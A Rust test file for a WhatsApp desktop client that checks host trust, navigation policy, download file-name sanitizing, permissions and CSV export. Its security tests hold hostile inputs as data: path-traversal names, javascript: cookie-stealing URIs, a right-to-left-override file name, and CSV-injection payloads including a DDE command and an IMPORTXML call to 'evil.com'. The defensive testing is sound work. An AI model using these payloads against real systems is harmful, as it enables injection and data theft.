//! Comprehensive 1:1 port of the 17 tests in `tests/test_whatsapp.cpp`
//! plus all new security tests required by Section 6.4.

#![deny(unsafe_op_in_unsafe_fn)]
#![warn(clippy::pedantic)]

use std::fs::{self, OpenOptions};
use std::io::Write;
use std::os::unix::fs::{PermissionsExt, symlink};
use std::path::Path;
use std::process::Command;
use std::time::Duration;
use tokio::sync::mpsc;
use whatsapp_core::CoreError;
use whatsapp_core::csv_export::{ChatMessage, format_csv, sanitize_csv_cell};
use whatsapp_core::downloads::{
    DownloadItem, DownloadManagerCore, apply_secure_file_permissions, get_unique_file_path,
    sanitize_file_name, write_downloaded_bytes_secure,
};
use whatsapp_core::media::{
    MediaEndpoint, MediaTranscodeOptions, detect_mime_type, parse_caller_payload,
    validate_scheme_request,
};
use whatsapp_core::policy::{
    NavigationDecision, evaluate_navigation, is_trusted_host, is_trusted_popout_url,
};
use whatsapp_core::settings::{AppSettings, SettingsStore, ThemeMode};
use whatsapp_core::system::{
    DesktopEnvironment, DisplayServer, SystemEnvInfo, parse_unread_count_from_title,
};
use whatsapp_ipc::{InstanceCommand, SingleInstanceServer, try_notify_existing_instance};
use whatsapp_mpris::{MprisController, PlaybackStatus};
use whatsapp_portal_share::{CaptureStreamConfig, ShareTarget};
use whatsapp_tray::TrayState;

#[test]
fn init_test_case() {
    // Equivalent of TestWhatsApp::initTestCase(): scheme registration + isolation readiness
    let res = validate_scheme_request("wa-media://play", Some("https://web.whatsapp.com"));
    assert_eq!(res.ok(), Some(MediaEndpoint::Play));
}

#[test]
fn test_trusted_host_security() {
    // Legitimate WhatsApp domains MUST be trusted
    assert!(is_trusted_host("web.whatsapp.com"));
    assert!(is_trusted_host("whatsapp.com"));
    assert!(is_trusted_host("static.whatsapp.net"));
    assert!(is_trusted_host("mmg.whatsapp.net"));
    assert!(is_trusted_host("pps.whatsapp.net"));

    // Untrusted / phishing / third-party domains MUST be blocked
    assert!(!is_trusted_host("evil.com"));
    assert!(!is_trusted_host("google.com"));
    assert!(!is_trusted_host("web.whatsapp.com.attacker.com"));
    assert!(!is_trusted_host("fake-whatsapp.com"));
    assert!(!is_trusted_host("whatsapp.com.phishing.net"));
    assert!(!is_trusted_host(""));
}

#[test]
fn test_download_sanitization() {
    // 1. Path traversal attacks
    let traversal1 = sanitize_file_name("../../etc/shadow", "image/jpeg");
    assert!(!traversal1.contains(".."));
    assert!(!traversal1.contains('/'));
    assert!(!traversal1.contains('\\'));
    assert!(
        Path::new(&traversal1)
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("jpg") || e.eq_ignore_ascii_case("jpeg"))
    );

    let traversal2 = sanitize_file_name("..\\..\\Windows\\System32\\cmd.exe", "video/mp4");
    assert!(!traversal2.contains(".."));
    assert!(!traversal2.contains('/'));
    assert!(!traversal2.contains('\\'));

    // 2. Illegal filesystem characters
    let special_chars = sanitize_file_name("my<special>:file*name?test|\".pdf", "application/pdf");
    for ch in ['<', '>', ':', '*', '?', '|', '"'] {
        assert!(!special_chars.contains(ch));
    }
    assert!(
        Path::new(&special_chars)
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("pdf"))
    );

    // 3. Missing extension fallback based on MIME type
    assert!(
        Path::new(&sanitize_file_name("family_photo", "image/jpeg"))
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("jpg"))
    );
    assert!(
        Path::new(&sanitize_file_name("voice_message", "audio/ogg"))
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("ogg"))
    );
    assert!(
        Path::new(&sanitize_file_name("clip", "video/mp4"))
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("mp4"))
    );
    assert!(
        Path::new(&sanitize_file_name("invoice", "application/pdf"))
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("pdf"))
    );

    // 4. Empty name handling
    let empty_name = sanitize_file_name("", "image/png");
    assert!(!empty_name.is_empty());
    assert!(
        Path::new(&empty_name)
            .extension()
            .is_some_and(|e| e.eq_ignore_ascii_case("png"))
    );
}

#[test]
fn test_unique_file_naming() {
    let temp_dir = tempfile::tempdir().expect("tempdir");
    let dir_path = temp_dir.path();
    let canonical_dir = fs::canonicalize(dir_path).expect("canonical");

    let original_file = canonical_dir.join("test.png");
    let mut f1 = OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .open(&original_file)
        .expect("create test.png");
    f1.write_all(b"first file").expect("write");

    let unique1 = get_unique_file_path(dir_path, "test.png").expect("unique1");
    assert_eq!(unique1, canonical_dir.join("test (1).png"));

    let mut f2 = OpenOptions::new()
        .write(true)
        .create(true)
        .truncate(true)
        .open(&unique1)
        .expect("create test (1).png");
    f2.write_all(b"second file").expect("write");

    let unique2 = get_unique_file_path(dir_path, "test.png").expect("unique2");
    assert_eq!(unique2, canonical_dir.join("test (2).png"));
}

#[test]
fn test_secure_file_permissions() {
    let temp_dir = tempfile::tempdir().expect("tempdir");
    let file_path = temp_dir.path().join("document.pdf");

    fs::write(&file_path, b"PDF content").expect("write");
    fs::set_permissions(&file_path, fs::Permissions::from_mode(0o755)).expect("chmod 755");

    apply_secure_file_permissions(&file_path).expect("clamp 0644");

    let mode = fs::metadata(&file_path).expect("meta").permissions().mode() & 0o777;
    assert_eq!(mode & 0o600, 0o600, "owner must have rw");
    assert_eq!(mode & 0o111, 0, "file must NEVER have any execute bits");
    assert_eq!(mode, 0o644);
}

#[test]
fn test_settings_persistence() {
    let temp_dir = tempfile::tempdir().expect("tempdir");
    let settings_path = temp_dir.path().join("settings.toml");
    let store = SettingsStore::with_path(settings_path);

    // Default theme mode should be Dark (1)
    let defaults = store.load().expect("default load");
    assert_eq!(defaults.theme_mode, ThemeMode::Dark);
    assert_eq!(defaults.theme_mode.as_code(), 1);

    let updated = AppSettings {
        download_directory: "/tmp/whatsapp_test_dl".into(),
        auto_download: false,
        theme_mode: ThemeMode::Light, // 2
        zoom_factor: 1.25,
        notifications_enabled: true,
        ..AppSettings::default()
    };
    store.save(&updated).expect("save");

    let reloaded = store.load().expect("reload");
    assert_eq!(
        reloaded.download_directory.to_string_lossy(),
        "/tmp/whatsapp_test_dl"
    );
    assert!(!reloaded.auto_download);
    assert_eq!(reloaded.theme_mode, ThemeMode::Light);
    assert_eq!(reloaded.theme_mode.as_code(), 2);
    assert!((reloaded.zoom_factor - 1.25).abs() < 1e-6);
    assert!(reloaded.notifications_enabled);

    // Verify Dark (1) and System (0) round-trip
    let mut dark_again = reloaded;
    dark_again.theme_mode = ThemeMode::Dark;
    store.save(&dark_again).expect("save dark");
    assert_eq!(store.load().expect("load dark").theme_mode.as_code(), 1);

    let mut sys_mode = dark_again;
    sys_mode.theme_mode = ThemeMode::System;
    store.save(&sys_mode).expect("save system");
    assert_eq!(store.load().expect("load system").theme_mode.as_code(), 0);
}

#[test]
fn test_tray_manager_badging() {
    let mut tray = TrayState::with_default_icon().expect("tray icon");

    tray.set_unread_count(0).expect("count 0");
    assert_eq!(tray.unread_count(), 0);
    assert!(!tray.current_icon().rgba.is_empty());

    tray.set_unread_count(1).expect("count 1");
    assert_eq!(tray.unread_count(), 1);
    assert!(!tray.current_icon().rgba.is_empty());

    tray.set_unread_count(15).expect("count 15");
    assert_eq!(tray.unread_count(), 15);
    assert!(!tray.current_icon().rgba.is_empty());

    tray.set_unread_count(120).expect("count 120 -> 99+");
    assert_eq!(tray.unread_count(), 120);
    assert!(tray.tooltip().contains("120"));

    tray.set_muted(true);
    assert!(tray.is_muted());
    tray.set_muted(false);
    assert!(!tray.is_muted());
}

#[tokio::test]
async fn test_mpris_player_states() {
    let (tx, _rx) = mpsc::unbounded_channel();
    let player = MprisController::connect_or_offline(tx).await;
    player
        .set_playback_status(PlaybackStatus::Playing)
        .await
        .expect("Playing");
    assert_eq!(player.playback_status().as_str(), "Playing");
    player
        .set_playback_status(PlaybackStatus::Paused)
        .await
        .expect("Paused");
    assert_eq!(player.playback_status().as_str(), "Paused");
    player
        .set_playback_status(PlaybackStatus::Stopped)
        .await
        .expect("Stopped");
    assert_eq!(player.playback_status().as_str(), "Stopped");
}

#[tokio::test]
async fn test_single_instance_ipc() {
    let dir = tempfile::tempdir().expect("tempdir");
    let sock_path = dir.path().join("whatsapp_unit_test_ipc_socket.sock");

    let server = SingleInstanceServer::bind(sock_path.clone()).expect("bind server");
    let (tx, mut rx) = mpsc::unbounded_channel();
    let handle = server.spawn_loop(tx);

    let notified = try_notify_existing_instance(&sock_path)
        .await
        .expect("notify");
    assert!(notified);

    let cmd = tokio::time::timeout(Duration::from_secs(1), rx.recv())
        .await
        .expect("timeout")
        .expect("command");
    assert_eq!(cmd, InstanceCommand::Show);
    handle.abort();
}

#[test]
fn test_system_integration() {
    let env_info = SystemEnvInfo::detect();
    assert!(!env_info.desktop.as_str().is_empty());

    let gnome_wayland = SystemEnvInfo::detect_from_values(
        "ubuntu:GNOME",
        "ubuntu",
        "",
        "",
        "wayland-0",
        ":0",
        "wayland",
    );
    assert_eq!(gnome_wayland.desktop, DesktopEnvironment::Gnome);
    assert_eq!(gnome_wayland.display_server, DisplayServer::Wayland);

    let kde_x11 = SystemEnvInfo::detect_from_values("", "", "", "true", "", ":0", "x11");
    assert_eq!(kde_x11.desktop, DesktopEnvironment::Kde);
    assert_eq!(kde_x11.display_server, DisplayServer::X11);

    assert_eq!(parse_unread_count_from_title("(3) WhatsApp"), 3);
    assert_eq!(parse_unread_count_from_title("WhatsApp"), 0);
}

#[test]
fn test_popout_window_lifecycle() {
    assert!(is_trusted_popout_url(
        "https://web.whatsapp.com/call/popout"
    ));
    assert!(is_trusted_popout_url("about:blank"));
    assert!(!is_trusted_popout_url(
        "https://malicious-site.com/fakecall"
    ));
    assert!(!is_trusted_popout_url("file:///etc/passwd"));
}

#[test]
fn test_media_codec_support() {
    let opts = MediaTranscodeOptions::default();
    assert_eq!(opts.video_bitrate_kbps, 1500);
    assert_eq!(opts.cpu_used, 8);
    assert!(opts.hardware_acceleration);

    // Check WebM / MP4 / OGG / PNG / JPEG MIME sniffing support
    assert_eq!(
        detect_mime_type(&[0x1A, 0x45, 0xDF, 0xA3, 0x01]),
        "video/webm"
    );
    assert_eq!(
        detect_mime_type(&[0x00, 0x00, 0x00, 0x18, b'f', b't', b'y', b'p']),
        "video/mp4"
    );
    assert_eq!(detect_mime_type(b"OggS\x00"), "audio/ogg");

    // Optionally verify ffmpeg binary availability when installed on host
    if let Ok(output) = Command::new("ffmpeg").arg("-encoders").output()
        && output.status.success()
    {
        let stdout = String::from_utf8_lossy(&output.stdout);
        assert!(
            stdout.contains("libvpx") || stdout.contains("vp9_vaapi"),
            "expected ffmpeg VP8/VP9 encoder support"
        );
    }
}

#[test]
fn test_screen_sharing_integration() {
    let cfg = CaptureStreamConfig::default();
    assert_eq!(cfg.target_fps, 30);
    assert_eq!(cfg.max_resolution_width, 1920);
    assert_eq!(cfg.max_resolution_height, 1080);
    assert!(cfg.enable_audio_share);

    // Narrow portal scopes
    assert_ne!(
        ShareTarget::Monitor.to_source_type(),
        ShareTarget::Window.to_source_type()
    );
}

#[test]
fn test_media_scheme_handler() {
    // Untrusted/missing paths & valid endpoints
    assert!(matches!(
        validate_scheme_request("wa-media://app/transcode", Some("https://web.whatsapp.com")),
        Ok(MediaEndpoint::Transcode)
    ));
    assert!(matches!(
        validate_scheme_request("wa-media://play", Some("https://web.whatsapp.com")),
        Ok(MediaEndpoint::Play)
    ));
    assert!(matches!(
        validate_scheme_request("wa-media://caller", Some("https://web.whatsapp.com")),
        Ok(MediaEndpoint::Caller)
    ));

    // Unknown endpoint rejected
    assert!(matches!(
        validate_scheme_request("wa-media://unknown", Some("https://web.whatsapp.com")),
        Err(CoreError::UnknownMediaEndpoint(_))
    ));

    // Caller JSON payload parsing + XSS entity stripping
    let caller = parse_caller_payload(br#"{"name":"<b>Alice</b>","isVideo":true,"avatar":""}"#)
        .expect("caller payload");
    assert_eq!(caller.name, "bAlice/b");
    assert!(caller.is_video);
    assert!(caller.avatar_bytes.is_none());
}

#[test]
fn test_network_leak_defenses() {
    assert_eq!(
        evaluate_navigation("https://web.whatsapp.com/", false, true),
        NavigationDecision::Allow
    );
    assert_eq!(
        evaluate_navigation("wa-media://play", false, false),
        NavigationDecision::Allow
    );
    assert_eq!(
        evaluate_navigation("https://google.com/search", true, true),
        NavigationDecision::OpenExternal
    );
    assert_eq!(
        evaluate_navigation("https://facebook.com/tracker", true, true),
        NavigationDecision::OpenExternal
    );
    assert_eq!(
        evaluate_navigation("http://attacker.com/leak", true, true),
        NavigationDecision::OpenExternal
    );
}

#[test]
fn test_modern_rust_features() {
    // 1. Slice & string_view equivalent host checks
    assert!(is_trusted_host("web.whatsapp.com"));
    assert!(is_trusted_host("dyn.whatsapp.net"));
    assert!(!is_trusted_host("phishing-whatsapp.com.attacker.org"));
    assert!(!is_trusted_host("google.com"));

    // 2. Bounds-safe slice MIME sniffing
    let png_magic = [0x89_u8, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A];
    assert_eq!(detect_mime_type(&png_magic), "image/png");
    let jpeg_magic = [0xFF_u8, 0xD8, 0xFF, 0xE0, 0x00, 0x10, 0x4A, 0x46];
    assert_eq!(detect_mime_type(&jpeg_magic), "image/jpeg");
    let mp4_magic = [0x00_u8, 0x00, 0x00, 0x18, b'f', b't', b'y', b'p'];
    assert_eq!(detect_mime_type(&mp4_magic), "video/mp4");

    // 3. DownloadItem ordering & sort_history_by_progress
    let dir = tempfile::tempdir().expect("tempdir");
    let mut dm = DownloadManagerCore::new(Some(dir.path().to_path_buf())).expect("dm");
    let item1 = DownloadItem {
        id: "dl_1".into(),
        file_name: "image.png".into(),
        full_path: dir.path().join("image.png"),
        total_bytes: 1000,
        received_bytes: 500,
        progress: 50,
        timestamp_ms: 1_700_000_000_000,
        is_completed: false,
        is_failed: false,
        mime_type: "image/png".into(),
    };
    let item2 = DownloadItem {
        id: "dl_2".into(),
        file_name: "video.mp4".into(),
        full_path: dir.path().join("video.mp4"),
        total_bytes: 2000,
        received_bytes: 1800,
        progress: 90,
        timestamp_ms: 1_700_000_000_000,
        is_completed: false,
        is_failed: false,
        mime_type: "video/mp4".into(),
    };
    assert!(item1.cmp_order(&item2).is_lt());
    dm.record_download(item1);
    dm.record_download(item2);
    dm.sort_history_by_progress();
    assert_eq!(dm.history().first().expect("first").id, "dl_1");
    assert_eq!(dm.history().last().expect("last").id, "dl_2");
}

#[test]
fn cleanup_test_case() {
    // Explicit teardown check matching TestWhatsApp::cleanupTestCase
    assert_eq!(
        evaluate_navigation("", false, true),
        NavigationDecision::Block
    );
}

// =========================================================================
// Section 6.4 Mandatory Additional Security Tests
// =========================================================================

#[test]
fn test_negative_navigation_non_whitelisted_blocked() {
    let blocked_payloads = [
        "file:///etc/passwd",
        "qrc:///resources/index.html",
        "javascript:alert(document.cookie)",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:msgbox(1)",
        "https://user:pass@web.whatsapp.com/",
        "https://attacker@web.whatsapp.com/",
    ];
    for payload in blocked_payloads {
        assert_eq!(
            evaluate_navigation(payload, true, true),
            NavigationDecision::Block,
            "dangerous URI must be blocked: {payload}"
        );
    }

    let external_redirect_payloads = [
        "https://web.whatsapp.com.evil.example/login",
        "https://evil.example/?next=https://web.whatsapp.com",
        "http://web.whatsapp.com/",
    ];
    for payload in external_redirect_payloads {
        assert_ne!(
            evaluate_navigation(payload, true, true),
            NavigationDecision::Allow,
            "non-whitelisted/insecure URI must NOT be allowed inside webview: {payload}"
        );
    }
}

#[test]
fn test_negative_wa_media_untrusted_origin_rejected() {
    let bad_origins = [
        None,
        Some(""),
        Some("https://evil.com"),
        Some("https://web.whatsapp.com.attacker.com"),
        Some("http://web.whatsapp.com"),
        Some("file:///tmp/evil.html"),
        Some("null"),
    ];
    for origin in bad_origins {
        assert!(
            matches!(
                validate_scheme_request("wa-media://play", origin),
                Err(CoreError::UntrustedOrigin(_))
            ),
            "wa-media:// must reject untrusted origin {origin:?}"
        );
    }
}

#[test]
fn test_download_permissions_0644_across_traversal_table() {
    let dir = tempfile::tempdir().expect("tempdir");
    let canonical_dir = fs::canonicalize(dir.path()).expect("canonical");

    let table = [
        ("../../etc/passwd", "text/plain"),
        ("..\\..\\Windows\\win.ini", "text/plain"),
        ("/etc/shadow", "application/octet-stream"),
        ("evil\0payload.sh", "application/x-sh"),
        ("report\u{202E}gpj.exe", "application/octet-stream"),
        ("df\x7f.>>.1", "application/pdf"),
        ("...", "image/png"),
        ("", "application/pdf"),
    ];

    for (raw_name, mime) in table {
        let written = write_downloaded_bytes_secure(dir.path(), raw_name, mime, b"safe-bytes")
            .expect("secure write");
        assert_eq!(
            written.parent(),
            Some(canonical_dir.as_path()),
            "written path escaped downloads dir: {written:?}"
        );
        let mode = fs::metadata(&written).expect("meta").permissions().mode() & 0o777;
        assert_eq!(mode, 0o644, "file {written:?} did not have 0644 perms");
    }

    // Symlink target escape check
    let outside = tempfile::tempdir().expect("outside");
    let outside_target = outside.path().join("outside_secret.txt");
    fs::write(&outside_target, b"secret").expect("write outside");
    let link_path = dir.path().join("linked.txt");
    symlink(&outside_target, &link_path).expect("symlink");

    // Writing "linked.txt" must NOT overwrite symlink target; must allocate "linked (1).txt"
    let safe_next = write_downloaded_bytes_secure(dir.path(), "linked.txt", "text/plain", b"new")
        .expect("avoid symlink");
    assert_ne!(safe_next, link_path);
    assert_eq!(fs::read(&outside_target).expect("read"), b"secret");
}

#[test]
fn test_csv_cwe_1236_and_quoted_field_splitting() {
    for trigger in ['=', '+', '-', '@', '\t', '\r'] {
        let cell = format!("{trigger}SUM(A1:A2)");
        assert!(sanitize_csv_cell(&cell).starts_with('\''));
    }

    let msgs = vec![ChatMessage {
        timestamp: "=1+1".into(),
        sender: "+cmd|' /C calc'!A0".into(),
        content: "hello\",=IMPORTXML(\"http://evil.com\",\"//a\")".into(),
    }];
    let csv = format_csv(&msgs);
    let lines: Vec<&str> = csv.lines().collect();
    assert_eq!(lines.len(), 2, "embedded quotes must not split records");
    assert!(lines[1].starts_with("\"'=1+1\",\"'+cmd"));
}

#[tokio::test]
async fn test_ipc_second_launch_triggers_window_focus_command() {
    let dir = tempfile::tempdir().expect("tempdir");
    let sock = dir.path().join("focus_test.sock");
    let server = SingleInstanceServer::bind(sock.clone()).expect("bind");
    let (tx, mut rx) = mpsc::unbounded_channel();
    let handle = server.spawn_loop(tx);

    // Simulate second process launch notifying first instance
    assert!(
        try_notify_existing_instance(&sock)
            .await
            .expect("second launch")
    );

    // Verify first process focus command handler is actually invoked
    let mut focus_invoked = false;
    if let Ok(Some(InstanceCommand::Show)) =
        tokio::time::timeout(Duration::from_secs(1), rx.recv()).await
    {
        focus_invoked = true;
    }
    assert!(
        focus_invoked,
        "primary window focus command was not invoked"
    );
    handle.abort();
}

#[test]
fn test_deterministic_fuzz_filename_and_csv_sanitizers() {
    // Deterministic stress harness complementing cargo-fuzz targets in fuzz/
    let mut seed: u64 = 0x5EED_CAFE_BABE_1234;
    let alphabet = b"abcdefghijklmnopqrstuvwxyz0123456789./\\<>:\"|?*=+-@\t\r\n\0 ";
    for _ in 0..2000 {
        let len = (seed % 48) as usize;
        let mut s = String::with_capacity(len);
        for _ in 0..len {
            seed = seed.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1);
            let idx = ((seed >> 32) as usize) % alphabet.len();
            s.push(alphabet[idx] as char);
        }

        let clean = sanitize_file_name(&s, "application/pdf");
        assert!(!clean.is_empty());
        assert!(!clean.contains(".."));
        assert!(!clean.contains('/'));
        assert!(!clean.contains('\\'));
        assert!(!clean.contains('\0'));

        let safe_csv = sanitize_csv_cell(&s);
        assert!(
            !safe_csv.starts_with(['=', '+', '-', '@', '\t', '\r']),
            "unsanitized CSV cell prefix for {s:?}: {safe_csv:?}"
        );
    }
}
